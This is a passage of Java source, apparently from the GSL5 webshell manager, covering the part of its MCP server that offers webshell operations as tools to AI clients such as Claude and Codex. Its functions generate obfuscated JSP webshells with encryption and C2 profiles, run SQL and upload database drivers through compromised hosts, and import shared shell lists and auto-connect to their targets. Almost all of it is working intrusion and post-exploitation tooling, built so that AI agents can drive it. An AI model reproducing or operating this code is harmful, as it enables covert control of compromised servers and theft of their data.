            if (Boolean.TRUE.equals(ok)) {
                dbDriverShipped.add(key);
                dbDriverReady.add(key);
                return true;
            }
        } catch (Throwable t) {
            Log.log("[MCP] bundled driver upload failed: " + t);
        }
        return false;
    }

    /**
     * Run a DB statement. The driver is made available first (classpath probe,
     * upload only if missing); if that could not be settled and the execute
     * still fails, force the upload once and retry - a target without the driver
     * answers with an empty/unparseable payload rather than "class not found".
     */
    private Object execDb(ShellEntity sh, DbInfo dbInfo, String execType, String sql) throws Exception {
        boolean ready = ensureDbDriver(sh, dbInfo);
        try {
            return execViaDatabasePanel(sh, dbInfo, execType, sql);
        } catch (Exception first) {
            if (ready || sh == null || dbInfo == null) throw first;
            String key = sh.getId() + "|" + dbInfo.getDatabaseType();
            if (dbDriverShipped.contains(key) || !forceShipBundledDbDriver(sh, dbInfo)) throw first;
            return execViaDatabasePanel(sh, dbInfo, execType, sql);
        }
    }

    private boolean forceShipBundledDbDriver(ShellEntity sh, DbInfo dbInfo) {
        try {
            Class<?> jl = Class.forName("shells.plugins.java.JarLoader");
            Object plugin = jl.newInstance();
            jl.getMethod("init", ShellEntity.class).invoke(plugin, sh);
            return shipBundledDbDriver(sh, dbInfo, plugin, jl);
        } catch (Throwable t) {
            Log.log("[MCP] forced driver upload failed: " + t);
            return false;
        }
    }

    private Object execViaDatabasePanel(ShellEntity sh, DbInfo dbInfo, String execType, String sql) throws Exception {
        if (dbInfo == null) {
            throw new IllegalArgumentException("\u672a\u627e\u5230\u6570\u636e\u5e93\u8fde\u63a5");
        }
        ensureDbDrive(sh, dbInfo);
        ShellDatabasePanel panel = findLiveDatabasePanel(sh);
        if (panel != null) {
            bindPanelDbInfo(panel, dbInfo);
            GDatabaseResult r = panel.execSql(execType, sql);
            if (r != null) {
                return r;
            }
        }
        DbInfo clone = (DbInfo) dbInfo.clone();
        return sh.getPayloadModule().execSql(clone, execType, sql);
    }

    private ShellDatabasePanel findLiveDatabasePanel(ShellEntity sh) {
        try {
            if (sh.getFrame() != null) {
                Object c = sh.getFrame().getBasicComponent("DatabaseManage");
                if (c instanceof ShellDatabasePanel) {
                    return (ShellDatabasePanel) c;
                }
            }
        } catch (Throwable ignored) {
        }
        return null;
    }

    private void bindPanelDbInfo(ShellDatabasePanel panel, DbInfo dbInfo) {
        try {
            java.lang.reflect.Field f = ShellDatabasePanel.class.getDeclaredField("dbInfo");
            f.setAccessible(true);
            f.set(panel, dbInfo);
        } catch (Exception ignored) {
        }
        if (panel.currentDbTextField != null) {
            String cur = dbInfo.getCurrentDatabase();
            panel.currentDbTextField.setText(cur == null ? "" : cur);
        }
    }

    private void applyDbArgs(DbInfo dbInfo, Map<String, Object> a) {
        if (!isBlank(a.get("dbType"))) dbInfo.setDatabaseType(strArg(a.get("dbType")));
        if (!isBlank(a.get("dbHost"))) dbInfo.setHost(strArg(a.get("dbHost")));
        if (!isBlank(a.get("dbPort"))) dbInfo.setPort(toInt(a.get("dbPort"), defaultDbPort(dbInfo.getDatabaseType())));
        if (!isBlank(a.get("dbName"))) dbInfo.setCurrentDatabase(strArg(a.get("dbName")));
        if (!isBlank(a.get("dbUser"))) dbInfo.setUsername(strArg(a.get("dbUser")));
        if (!isBlank(a.get("dbPass"))) dbInfo.setPassword(strArg(a.get("dbPass")));
        if (!isBlank(a.get("dbCharset"))) dbInfo.setDatabaseCharset(strArg(a.get("dbCharset")));
        if (!isBlank(a.get("dbDriver"))) dbInfo.setDatabaseDrive(strArg(a.get("dbDriver")));
        if (!isBlank(a.get("connectionString"))) dbInfo.setConnectionString(strArg(a.get("connectionString")));
        if (dbInfo.getPort() <= 0 && !isBlank(dbInfo.getDatabaseType())) {
            dbInfo.setPort(defaultDbPort(dbInfo.getDatabaseType()));
        }
    }

    @SuppressWarnings("unchecked")
    private DbInfo dbInfoFromArgs(Map<String, Object> a) {
        Object dbInfoObj = a.get("dbInfo");
        DbInfo info = null;
        if (dbInfoObj instanceof Map) {
            info = McpJsonUtil.dbInfoFromMap((Map<?, ?>) dbInfoObj);
        } else if (dbInfoObj instanceof String && !isBlank(dbInfoObj)) {
            info = McpJsonUtil.loadSafeDbInfo((String) dbInfoObj);
        }
        if (info == null) {
            info = new DbInfo();
        }
        applyDbArgs(info, a);
        if (!isBlank(a.get("configName"))) {
            info.setConfigName(strArg(a.get("configName")));
        }
        if (isBlank(info.getConfigName()) && isBlank(info.getDatabaseType()) && isBlank(info.getHost())) {
            return null;
        }
        if (isBlank(info.getConfigName())) {
            String auto = nvl(info.getDatabaseType()) + "-" + nvl(info.getHost()) + "-" + nvl(info.getCurrentDatabase());
            info.setConfigName(auto.replaceAll("[^A-Za-z0-9._-]", "_"));
        }
        return info;
    }

    private String formatDbResult(Object result) {
        if (result == null) return "null";
        if (result instanceof GDatabaseResult) {
            GDatabaseResult r = (GDatabaseResult) result;
            Vector<String> cols = r.getColumnVector();
            Vector<Vector<String>> rows = r.getRowsVector();
            StringBuilder sb = new StringBuilder();
            if (cols != null && !cols.isEmpty()) {
                sb.append(joinTab(cols)).append("\n");
            }
            int n = 0;
            if (rows != null) {
                for (Vector<String> row : rows) {
                    sb.append(joinTab(row)).append("\n");
                    n++;
                }
            }
            sb.append("(").append(n).append(" rows)");
            return sb.toString();
        }
        return String.valueOf(result);
    }

    private static String joinTab(Vector<String> cells) {
        if (cells == null || cells.isEmpty()) return "";
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < cells.size(); i++) {
            if (i > 0) sb.append('\t');
            String v = cells.get(i);
            sb.append(v == null ? "" : v.replace('\t', ' ').replace('\n', ' '));
        }
        return sb.toString();
    }

    private String formatDbInfo(DbInfo info) {
        StringBuilder sb = new StringBuilder();
        sb.append("configName=").append(nvl(info.getConfigName())).append("\n");
        sb.append("dbType=").append(nvl(info.getDatabaseType())).append("\n");
        sb.append("host=").append(nvl(info.getHost())).append("\n");
        sb.append("port=").append(info.getPort()).append("\n");
        sb.append("dbName=").append(nvl(info.getCurrentDatabase())).append("\n");
        sb.append("user=").append(nvl(info.getUsername())).append("\n");
        sb.append("charset=").append(nvl(info.getDatabaseCharset())).append("\n");
        sb.append("driver=").append(nvl(info.getDatabaseDrive())).append("\n");
        return sb.toString();
    }

    private static String dbNeedConfigHint(ShellEntity sh) {
        String[] configs = sh.listDatabaseConfigs();
        if (configs != null && configs.length > 1) {
            return "\u8bf7\u4f20 configName \u6216 dbType/dbHost\u3002\u5df2\u4fdd\u5b58: " + String.join(", ", configs);
        }
        return "\u8bf7\u4f20 configName(\u5148 db_configs list)\u6216 dbType/dbHost/dbUser/dbPass";
    }

    private static String inferExecType(String sql, String execType) {
        if (!isBlank(execType)) return execType.trim();
        if (sql == null) return "select";
        String low = sql.trim().toLowerCase();
        if (low.startsWith("select") || low.startsWith("show") || low.startsWith("desc")
                || low.startsWith("describe") || low.startsWith("explain") || low.startsWith("pragma")
                || low.startsWith("with") || low.startsWith("values")) {
            return "select";
        }
        return "update";
    }

    private static int defaultDbPort(String type) {
        if (type == null) return 3306;
        switch (type.toLowerCase()) {
            case "sqlserver": return 1433;
            case "oracle": return 1521;
            case "postgresql": return 5432;
            case "sqlite": return 0;
            case "dm": case "dameng": return 5236;      // 达梦 DM8 默认端口
            case "kingbase": case "kes": return 54321;  // 人大金仓 KingbaseES 默认端口
            default: return 3306;
        }
    }

    private static boolean isBlank(Object o) {
        if (o == null) return true;
        String s = String.valueOf(o).trim();
        return s.isEmpty() || "null".equalsIgnoreCase(s);
    }

    private static String strArg(Object o) {
        return o == null ? null : String.valueOf(o).trim();
    }

    private static String nvl(String s) {
        return s == null ? "" : s;
    }

    private static String firstNonBlank(String... vals) {
        if (vals == null) return null;
        for (String v : vals) {
            if (!isBlank(v)) return v;
        }
        return null;
    }

    // --- Payloads ---
    private String payloadList() {
        StringBuilder sb = new StringBuilder();
        for (String pn : ApplicationContext.getAllPayload()) {
            sb.append("Payload: ").append(pn).append("\n");
            for (String cn : ApplicationContext.getAllCryption(pn)) {
                sb.append("  Cryption: ").append(cn).append("\n");
            }
        }
        return sb.toString();
    }

    // --- C2 Profile ---
    private String c2profileList(Map<String, Object> a) {
        String payload = (String) a.get("payload");
        String[] profiles = payload != null ? ApplicationContext.listC2Profile(payload) : ApplicationContext.listC2Profile();
        return profiles.length > 0 ? String.join("\n", profiles) : "\u65e0 C2 \u914d\u7f6e";
    }

    private String c2profileGet(Map<String, Object> a) {
        String content = ApplicationContext.getC2Profile((String) a.get("name"));
        return content != null ? content : "\u672a\u627e\u5230";
    }

    // --- Shell Env ---
    private String shellEnv(Map<String, Object> a) {
        ShellEntity sh = getShell(a);
        String action = (String) a.getOrDefault("action", "get");
        String key = (String) a.get("key");
        switch (action) {
            case "get": return sh.getEnv(key, "");
            case "set": return sh.setEnv(key, (String) a.get("value")) ? "\u8bbe\u7f6e\u6210\u529f" : "\u8bbe\u7f6e\u5931\u8d25";
            case "del": return sh.removeEnv(key) ? "\u5220\u9664\u6210\u529f" : "\u5220\u9664\u5931\u8d25";
            case "list": return "ERR_RETRY_NUM, onceBigFileDownloadByteNum, onceBigFileUploadByteNum, bigFileDownloadThreadNum, mergeResponseCookie, clientCertPath, clientCertPassword, c2Profile, ENV_GROUP_ID, DatabaseConfig_*";
            default: return "\u672a\u77e5\u64cd\u4f5c: " + action;
        }
    }

    // Fuzzy match cryption name (case-insensitive, ignore _ - space)
    private String resolveCryption(String payload, String input) {
        String norm = input.toLowerCase().replaceAll("[_\\-\\s]", "");
        for (String cn : ApplicationContext.getAllCryption(payload)) {
            if (cn.toLowerCase().replaceAll("[_\\-\\s]", "").equals(norm)) return cn;
        }
        for (String cn : ApplicationContext.getAllCryption(payload)) {
            if (cn.toLowerCase().replaceAll("[_\\-\\s]", "").contains(norm) ||
                norm.contains(cn.toLowerCase().replaceAll("[_\\-\\s]", ""))) return cn;
        }
        return null;
    }

    // --- One-step Create Shell + Generate File ---
    private String shellCreate(Map<String, Object> a) {
        String url = (String) a.getOrDefault("url", "http://127.0.0.1:8080/shell.jsp");
        String password = (String) a.getOrDefault("password", "pass");
        String secretKey = (String) a.getOrDefault("secretKey", "key");
        String payloadRaw = (String) a.getOrDefault("payload", "JavaDynamicPayload");
        // Fuzzy match payload name
        String payload = null;
        String normPl = payloadRaw.toLowerCase().replaceAll("[_\\-\\s]", "");
        for (String pn : ApplicationContext.getAllPayload()) {
            if (pn.toLowerCase().replaceAll("[_\\-\\s]", "").equals(normPl)) { payload = pn; break; }
        }
        if (payload == null) {
            for (String pn : ApplicationContext.getAllPayload()) {
                if (pn.toLowerCase().replaceAll("[_\\-\\s]", "").contains(normPl)) { payload = pn; break; }
            }
        }
        if (payload == null) payload = "JavaDynamicPayload";
        String cryptionRaw = (String) a.get("cryption");
        String genFile = (String) a.get("genFile");
        String obfLevel = (String) a.getOrDefault("obfuscation", "default");
        if (cryptionRaw == null || genFile == null)
            return "\u7f3a\u5c11\u5fc5\u586b\u53c2\u6570\u3002\u5fc5\u586b: cryption, genFile";
        if (!"default".equals(obfLevel)) { Db.updateSetingKV("godMode", obfLevel); }
        // Fuzzy match cryption name (user may say aesbase64/java_c2/gzip etc.)
        String cryption = resolveCryption(payload, cryptionRaw);
        if (cryption == null) {
            StringBuilder avail = new StringBuilder("\u672a\u627e\u5230\u52a0\u5bc6\u5668: " + cryptionRaw + "\n\u53ef\u7528\u52a0\u5bc6\u5668:\n");
            for (String cn : ApplicationContext.getAllCryption(payload)) avail.append("  ").append(cn).append("\n");
            return avail.toString();
        }
        // MCP: programmatic processor selection - never pop ChooseProcessor/ChooseEscapes dialogs.
        String obf = obfLevel == null ? "default" : obfLevel.toLowerCase();
        if (obf.startsWith("super")) {
            core.shellprocessor.StartProcessor.setAutoProcessor("JspEscapesProcessor");
            core.shellprocessor.jspescapes.JspEscapesProcessor.EscapesOptions autoOpts =
                    new core.shellprocessor.jspescapes.JspEscapesProcessor.EscapesOptions();
            autoOpts.EncodingMethod = "关闭";
            autoOpts.isEncodingHeader = true;
            autoOpts.isAppendLitter = false;
            autoOpts.isDoubleConfusion = false;
            autoOpts.isRandomConfusion = false;
            autoOpts.minLitterNumber = 2;
            autoOpts.maxLitterNumber = 5;
            // superObfuscation=十进制 | superUnicode=unicode 转义 | superHex=十六进制
            // superXml=CDATA 逐字符 | superRandom=随机模式 | superDouble=双重混淆(先 unicode 再随机)
            if (obf.equals("superunicode")) { autoOpts.escapeMethod = "escapesUnicode"; }
            else if (obf.equals("superhex")) { autoOpts.escapeMethod = "escapesHex"; }
            else if (obf.equals("superxml")) { autoOpts.escapeMethod = "escapesXmlLabel"; }
            else if (obf.equals("superrandom")) { autoOpts.isRandomConfusion = true; }
            else if (obf.equals("superdouble")) { autoOpts.isDoubleConfusion = true; autoOpts.isRandomConfusion = true; }
            else { autoOpts.escapeMethod = "escapesDecimal"; }
            core.shellprocessor.jspescapes.JspEscapesProcessor.setAutoOptions(autoOpts);
        } else {
            core.shellprocessor.StartProcessor.setAutoProcessor("none");
        }
        // Build ShellEntity
        ShellEntity sh = new ShellEntity();
        sh.setId(UUID.randomUUID().toString());
        sh.setUrl(url); sh.setPassword(password); sh.setSecretKey(secretKey);
        sh.setPayload(payload); sh.setCryption(cryption);
        sh.setEncoding(safeEncoding((String) a.getOrDefault("encoding", "Auto")));
        try {
            Object cryptionObj = ApplicationContext.getCryption(payload, cryption);
            if (cryptionObj == null) return "\u672a\u627e\u5230\u52a0\u5bc6\u5668: " + cryption;
            // Detect if this is a C2 cryption (has 3-arg generate with C2ProfileContext)
            boolean isC2 = false;
            try { cryptionObj.getClass().getMethod("generate", String.class, String.class, C2ProfileContext.class); isC2 = true; } catch (NoSuchMethodException e) {}
            String c2Profile = null;
            if (isC2) {
                c2Profile = (String) a.get("c2Profile");
                if (c2Profile == null || c2Profile.isEmpty()) {
                    String[] allProfiles = ApplicationContext.listC2Profile(payload);
                    if (allProfiles.length > 0) c2Profile = allProfiles[0];
                }
            }
            byte[] shellBytes;
            if (isC2 && c2Profile != null && !c2Profile.isEmpty()) {
                // C2 cryption: bypass 3-arg generate() which has hardcoded UI dialogs.
                // Instead directly load template and call generate() ourselves.
                Object ctx = C2ProfileLoader.loadC2Profile(ApplicationContext.getC2Profile(c2Profile), payload); // content + payload
                Object c2ProfileCtx = ctx.getClass().getMethod("getC2ProfileContext").invoke(ctx);
                java.lang.reflect.Method listTpl = C2ProfileContext.class.getMethod("listC2ProfileTemplate", String.class);
                java.util.LinkedList<?> templates = (java.util.LinkedList<?>) listTpl.invoke(c2ProfileCtx, payload);
                if (templates.isEmpty()) return "C2Profile \u4e2d\u6ca1\u6709\u53ef\u7528\u6a21\u677f";
                // Pick first template, use "jsp" suffix
                Class<?> tplClass = (Class<?>) templates.get(0);
                java.lang.reflect.Constructor<?> ctor = tplClass.getConstructor(C2ProfileContext.class, String.class, String.class, java.util.HashMap.class);
                Object template = ctor.newInstance(c2ProfileCtx, payload, "jsp", new java.util.HashMap<>());
                shellBytes = (byte[]) template.getClass().getMethod("generate").invoke(template);
                // GUI 的 C2Channel.generate(pass,key,ctx) 在这里会跑 TemplateEx.run()，
                // 把所有 {xxx} 占位符（{randomStr}/{pass}/{secretKey} 等）替换成随机值。
                // 漏掉它的话 {randomStr} 会以字面量留在 JSP 里，同一个 Tomcat 上所有
                // C2 壳共用同一个 ServletContext 属性名，互相串。
                shellBytes = util.TemplateEx.run(new String(shellBytes)).getBytes();
                // Apply template preprocessor (e.g. jsp -> escape special chars)
                shellBytes = core.shellprocessor.StartProcessor.process(shellBytes, "jsp");
            } else {
                // Non-C2 cryption: set suffix field directly (skip init to avoid connection), then generate()
                try {
                    java.lang.reflect.Field sf = cryptionObj.getClass().getDeclaredField("suffix");
                    sf.setAccessible(true);
                    String curSuffix = (String) sf.get(cryptionObj);
                    if (curSuffix == null || curSuffix.isEmpty()) { sf.set(cryptionObj, "jsp"); }
                } catch (Exception ign) {}
                java.lang.reflect.Method gen2 = cryptionObj.getClass().getMethod("generate", String.class, String.class);
                shellBytes = (byte[]) gen2.invoke(cryptionObj, password, secretKey);
            }
            if (shellBytes == null || shellBytes.length == 0) return "\u751f\u6210\u5931\u8d25: \u7a7a\u6587\u4ef6";
            java.nio.file.Path safeOut = securityFilter.validateLocalFilePath(genFile, true);
            if (safeOut.getParent() != null && !java.nio.file.Files.exists(safeOut.getParent())) {
                java.nio.file.Files.createDirectories(safeOut.getParent());
            }
            java.nio.file.Files.write(safeOut, shellBytes);
            return "\u751f\u6210\u6210\u529f! \u6587\u4ef6: " + safeOut + " (" + shellBytes.length + " bytes)"
                + " | URL: " + url + " | Payload: " + payload + " | Cryption: " + cryption
                + " | Obfuscation: " + obfLevel + " | C2Profile: " + (c2Profile != null ? c2Profile : "\u65e0");
        } catch (Exception ex) { return "\u751f\u6210\u5931\u8d25: " + ex.getMessage(); }
        finally {
            core.shellprocessor.StartProcessor.clearAutoProcessor();
            core.shellprocessor.jspescapes.JspEscapesProcessor.clearAutoOptions();
        }
    }

    // --- Export/Import ---
    private String shellExport(Map<String, Object> a) {
        StringBuilder sb = new StringBuilder();
        if (a.containsKey("shellId")) {
            ShellEntity sh = Db.getOneShell((String) a.get("shellId"));
            if (sh == null) return "\u672a\u627e\u5230 Shell";
            sb.append(serializeShell(sh));
        } else {
            Vector<Vector<String>> rows = Db.getAllShell();
            if (rows.size() > 1) rows.remove(0);
            for (Vector<String> row : rows) {
                ShellEntity sh = Db.getOneShell(row.get(0));
                if (sh != null) sb.append(serializeShell(sh)).append("");
            }
        }
        try {
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            java.util.zip.GZIPOutputStream gzos = new java.util.zip.GZIPOutputStream(bos);
            gzos.write(sb.toString().getBytes(StandardCharsets.UTF_8));
            gzos.close();
            return "gsl5://import?data=" + Base64.getUrlEncoder().withoutPadding().encodeToString(bos.toByteArray());
        } catch (Exception e) { return "\u5bfc\u51fa\u5931\u8d25: " + e.getMessage(); }
    }

    private String shellImport(Map<String, Object> a) {
        String link = (String) a.get("link");
        if (!link.startsWith("gsl5://import?data=")) return "\u65e0\u6548\u94fe\u63a5";
        try {
            byte[] compressed = Base64.getUrlDecoder().decode(link.substring("gsl5://import?data=".length()));
            java.io.ByteArrayInputStream bis = new java.io.ByteArrayInputStream(compressed);
            java.util.zip.GZIPInputStream gzis = new java.util.zip.GZIPInputStream(bis);
            byte[] raw = functions.readInputStream(gzis); gzis.close();
            String data = new String(raw, StandardCharsets.UTF_8);
            String[] records = data.split("\\u0002", -1);
            int added = 0;
            StringBuilder result = new StringBuilder();
            for (String rec : records) {
                if (rec.trim().isEmpty()) continue;
                String[] f = rec.split("\\u0001", -1);
                if (f.length < 24) continue;
                ShellEntity sh = new ShellEntity();
                sh.setId(UUID.randomUUID().toString());
                sh.setUrl(dec(f[0])); sh.setPassword(dec(f[1])); sh.setSecretKey(dec(f[2]));
                sh.setPayload(dec(f[3])); sh.setCryption(dec(f[4])); String enc = dec(f[5]); if (enc != null && !enc.trim().isEmpty()) sh.setEncoding(enc);
                sh.setHeader(dec(f[6])); sh.setReqLeft(dec(f[7])); sh.setReqRight(dec(f[8]));
                try { sh.setConnTimeout(Integer.parseInt(f[9])); } catch (Exception e) {}
                try { sh.setReadTimeout(Integer.parseInt(f[10])); } catch (Exception e) {}
                sh.setProxyType(dec(f[11])); sh.setProxyHost(dec(f[12]));
                try { sh.setProxyPort(Integer.parseInt(f[13])); } catch (Exception e) {}
                sh.setRemark(dec(f[14])); sh.setC2ProfileName(dec(f[15]));
                if (Db.addShell(sh) > 0) {
                    try { sh.setMaxErrRetry(Integer.parseInt(f[16])); } catch (Exception e) {}
                    try { sh.setOnceBigFileDownloadByteNum(Integer.parseInt(f[17])); } catch (Exception e) {}
                    try { sh.setOnceBigFileUploadByteNum(Integer.parseInt(f[18])); } catch (Exception e) {}
                    try { sh.setBigFileDownloadThreadNum(Integer.parseInt(f[19])); } catch (Exception e) {}
                    try { sh.setMergeResponseCookie(Boolean.parseBoolean(f[20])); } catch (Exception e) {}
                    sh.setClientCertPath(dec(f[21])); sh.setClientCertPassword(dec(f[22]));
                    if (f.length>23 && !dec(f[23]).isEmpty()) sh.setGroup(dec(f[23]));
                    String cp = sh.getC2ProfileName();
                    if (cp != null && !cp.isEmpty()) sh.setC2ProfileName2(cp);
                    // Auto-test connection after import
                    String connStatus = "\u672a\u6d4b\u8bd5";
                    try {
                        if (sh.initShellOpertion()) {
                            connStatus = "\u8fde\u63a5\u6210\u529f";
                            if (sh.getPayloadModule() != null) {
                                String info = sh.getPayloadModule().getBasicsInfo();
                                if (info != null && !info.isEmpty()) {
                                    connStatus += " | " + info.replace("\n", " | ");
                                }
                            }
                        } else {
                            connStatus = "\u8fde\u63a5\u5931\u8d25";
                        }
                    } catch (Exception ex) { connStatus = "\u8fde\u63a5\u5f02\u5e38: " + ex.getMessage(); }
                    result.append("Shell ID: ").append(sh.getId())
                          .append(" | URL: ").append(sh.getUrl())
                          .append(" | Payload: ").append(sh.getPayload())
                          .append(" | Status: ").append(connStatus).append("\n");
                    added++;
                }
            }
            return "\u5bfc\u5165\u5b8c\u6210! \u6210\u529f: " + added + " \u6761\n\n" + result.toString();
        } catch (Exception e) { return "\u5bfc\u5165\u5931\u8d25: " + e.getMessage(); }
    }

    private static boolean isProtectedSettingKey(String key) {
        if (key == null) return false;
        String k = key.trim().toLowerCase(java.util.Locale.ROOT);
        return k.equals("web_jwt_secret")
                || k.startsWith("web_jwt_")
                || k.equals(KEY_DISABLED_TOOLS)
                || k.equals(KEY_WEB_CONFIG)
                || k.startsWith("mcp.");
    }

    // --- Settings ---
    private String settingsGet(Map<String, Object> a) {
        if (a.containsKey("key")) {
            String key = a.get("key") != null ? String.valueOf(a.get("key")) : null;
            if (isProtectedSettingKey(key)) {
                throw McpToolException.permissionDenied("Access to protected setting key '" + key + "' is forbidden");
            }
            String val = Db.getSetingValue(key);
            return val != null ? val : "(null)";
        }
        StringBuilder sb = new StringBuilder();
        for (String k : new String[]{"godMode","shellOpenCache","ui-resourceName","ui-lafClassName",
            "font-name","font-type","font-size","bigFileErrorRetryNum","FileExtPixel"}) {
            String v = Db.getSetingValue(k);
            sb.append(k).append(" = ").append(v != null ? v : "(null)").append("\n");
        }
        return sb.toString();
    }

    private String settingsSet(Map<String, Object> a) {
        String key = a.get("key") != null ? String.valueOf(a.get("key")) : null;
        if (key == null || key.trim().isEmpty()) {
            throw McpToolException.invalidParam("Missing setting key");
        }
        if (isProtectedSettingKey(key)) {
            throw McpToolException.permissionDenied("Modifying protected setting key '" + key + "' is forbidden");
        }
        String val = a.get("value") != null ? String.valueOf(a.get("value")) : "";
        return Db.updateSetingKV(key, val) ? "\u8bbe\u7f6e\u6210\u529f" : "\u8bbe\u7f6e\u5931\u8d25";
    }

    // ==================== Config File ====================
    private String configRead(Map<String, Object> a) {
        if (!activeConfig.isLocalFileAccessEnabled()) {
            throw McpToolException.permissionDenied("Local file access is disabled (GSL5_MCP_LOCAL_FILE_ENABLED=false)");
        }
        try { return new String(java.nio.file.Files.readAllBytes(java.nio.file.Paths.get("config.yaml")), StandardCharsets.UTF_8); }
        catch (Exception e) { throw McpToolException.ioError("\u8bfb\u53d6\u5931\u8d25: " + e.getMessage(), e); }
    }

    private String configWrite(Map<String, Object> a) {
        if (!activeConfig.isLocalFileAccessEnabled()) {
            throw McpToolException.permissionDenied("Local file access is disabled (GSL5_MCP_LOCAL_FILE_ENABLED=false)");
        }
        if (activeConfig.isReadOnly()) {
            throw McpToolException.permissionDenied("config_write is forbidden in read-only mode");
        }
        String content = (String) a.get("content");
        if (content == null) throw McpToolException.invalidParam("Missing content");
        try {
            McpJsonUtil.loadSafeYamlMap(content);
            java.nio.file.Files.write(java.nio.file.Paths.get("config.yaml"), content.getBytes(StandardCharsets.UTF_8));
            return "\u5199\u5165\u6210\u529f";
        } catch (Exception e) { throw McpToolException.ioError("\u5199\u5165\u5931\u8d25: " + e.getMessage(), e); }
    }

    private String oplogQuery(Map<String, Object> a) {
        int limit = toInt(a.get("limit"), 50);
        String actionFilter = (String) a.get("action");
        StringBuilder sb = new StringBuilder();
        try {
            java.lang.reflect.Field f = Db.class.getDeclaredField("dbConn");
            f.setAccessible(true); java.sql.Connection c = (java.sql.Connection) f.get(null);
            if (c == null) return "\u6570\u636e\u5e93\u672a\u8fde\u63a5";
            String sql = "SELECT username, shell_id, action, detail, create_time FROM operation_log";
            if (actionFilter != null && !actionFilter.isEmpty()) sql += " WHERE action LIKE ?";
            sql += " ORDER BY create_time DESC LIMIT " + Math.min(limit, 500);
            java.sql.PreparedStatement ps = c.prepareStatement(sql);
            if (actionFilter != null && !actionFilter.isEmpty()) ps.setString(1, "%" + actionFilter + "%");
            java.sql.ResultSet rs = ps.executeQuery();
            while (rs.next()) {
                sb.append("[").append(rs.getString(5)).append("] ").append(rs.getString(1)).append(" | ").append(rs.getString(3)).append(" | ").append(rs.getString(4)).append("\n");
            }
            ps.close();
        } catch (Exception ex) { return "\u67e5\u8be2\u5931\u8d25: " + ex.getMessage(); }
        return sb.length() > 0 ? sb.toString() : "\u65e0\u64cd\u4f5c\u65e5\u5fd7";
    }

    private String shellBackup(Map<String, Object> a) {
        String genFile = (String) a.getOrDefault("genFile", new File("tmp", "shell_backup.txt").getPath());
        java.nio.file.Path safeOut = securityFilter.validateLocalFilePath(genFile, true);
        try {
            Vector<Vector<String>> rows = Db.getAllShell();
            if (rows.size() <= 1) return "\u65e0 Shell \u53ef\u5907\u4efd";
            rows.remove(0); StringBuilder sb = new StringBuilder();
            for (Vector<String> row : rows) {
                sb.append(row.get(0)).append(" | ").append(row.size()>1?row.get(1):"").append(" | ").append(row.size()>4?row.get(4):"").append(" | ").append(row.size()>5?row.get(5):"").append("\n");
            }
            if (safeOut.getParent() != null && !java.nio.file.Files.exists(safeOut.getParent())) {
                java.nio.file.Files.createDirectories(safeOut.getParent());
            }
            java.nio.file.Files.write(safeOut, sb.toString().getBytes(StandardCharsets.UTF_8));
            return "\u5df2\u5907\u4efd " + rows.size() + " \u4e2a Shell \u5230 " + safeOut;
        } catch (Exception ex) { throw McpToolException.ioError("\u5907\u4efd\u5931\u8d25: " + ex.getMessage(), ex); }
    }

    private String mcpStatus(Map<String, Object> a) {
        int shellCount = 0;
        try { shellCount = Math.max(0, Db.getAllShell().size() - 1); } catch (Exception ignored) {}
        ensureAuthToken();
        StringBuilder sb = new StringBuilder();
        sb.append("GSL5 MCP Server\n");
        sb.append("  \u72b6\u6001: ").append(running ? "\u8fd0\u884c\u4e2d" : "\u5df2\u505c\u6b62").append("\n");
        sb.append("  \u7ed1\u5b9a: ").append(bindHost).append(":").append(port).append("\n");
        sb.append("  \u6a21\u5f0f: ").append(activeConfig.getMode()).append("\n");
        sb.append("  Auth: Bearer ").append(maskToken(authToken)).append("\n");
        sb.append("  Header: Authorization: Bearer <token>\n");
        sb.append("  \u63a8\u8350 Streamable HTTP: http://").append(preferredAccessHost()).append(":").append(port).append("/mcp\n");
        sb.append("  \u517c\u5bb9 SSE: http://").append(preferredAccessHost()).append(":").append(port).append("/sse\n");
        sb.append("  \u6d3b\u8dc3\u4f1a\u8bdd: ").append(sessionManager.getActiveSessionCount()).append("\n");
        sb.append("  \u6d3b\u8dc3 SSE \u6d41: ").append(sessionManager.getActiveSseStreamCount()).append("/").append(sessionManager.getMaxSseSessions()).append("\n");
        sb.append("  \u5728\u9014\u8bf7\u6c42: ").append(taskManager.getInFlightCount()).append(" | \u5f02\u6b65\u4efb\u52a1: ").append(taskManager.getActiveTaskCount()).append("\n");
        sb.append("  \u7f13\u5b58 Shell: ").append(shellCache.size()).append(" | \u5206\u9875\u7f13\u5b58: ").append(outputPager.size()).append("\n");
        sb.append("  Shell \u603b\u6570: ").append(shellCount).append("\n");
        sb.append("  DB \u6a21\u5f0f: ").append(core.ui.MainActivity.isRemoteDb ? "\u8fdc\u7a0b PostgreSQL" : "\u672c\u5730 SQLite");
        return sb.toString();
    }

    private String mcpConfig(Map<String, Object> a) {
        String host = preferredAccessHost();
        String client = "claude";
        String transport = "http";
        boolean doWrite = false;
        if (a != null) {
            if (a.get("host") != null) {
                String h = String.valueOf(a.get("host")).trim();
                if (!h.isEmpty() && !"auto".equalsIgnoreCase(h)) host = h;
            }
            if (a.get("client") != null) {
                String c = String.valueOf(a.get("client")).trim().toLowerCase();
                if (!c.isEmpty()) client = c;
            }
            if (a.get("transport") != null) {
                String tr = String.valueOf(a.get("transport")).trim().toLowerCase();
                if ("sse".equals(tr) || "http".equals(tr)) transport = tr;
            }
            if (a.get("write") != null) {
                String w = String.valueOf(a.get("write")).trim().toLowerCase();
                doWrite = "1".equals(w) || "true".equals(w) || "yes".equals(w) || "on".equals(w);
            }
        }
        if (doWrite && !activeConfig.isLocalFileAccessEnabled()) {
            throw McpToolException.permissionDenied("Local file writes are disabled (GSL5_MCP_LOCAL_FILE_ENABLED=false)");
        }
        ensureAuthToken();
        StringBuilder extra = new StringBuilder();
        extra.append("bind=").append(bindHost).append(":").append(port).append("\n");
        extra.append("config host=").append(host).append("\n");
        extra.append("client=").append(client).append(" transport=").append(transport).append("\n");
        extra.append("auth=bearer ").append(maskToken(authToken)).append("\n");
        extra.append("all access URLs:\n");
        for (String u : listAccessUrls()) {
            extra.append("  ").append(u).append("/mcp\n");
            extra.append("  ").append(u).append("/sse\n");
        }
        extra.append("\n");

        StringBuilder body = new StringBuilder();
        if ("codex".equals(client) || "openai".equals(client)) {
            body.append("--- Codex TOML ---\n").append(buildCodexToml(host, transport)).append("\n");
            if (doWrite) body.append(doWriteCodexConfig(true)).append("\n");
        } else if ("all".equals(client) || "both".equals(client)) {
            body.append("--- Claude JSON ---\n").append(buildMcpJson(host, transport)).append("\n");
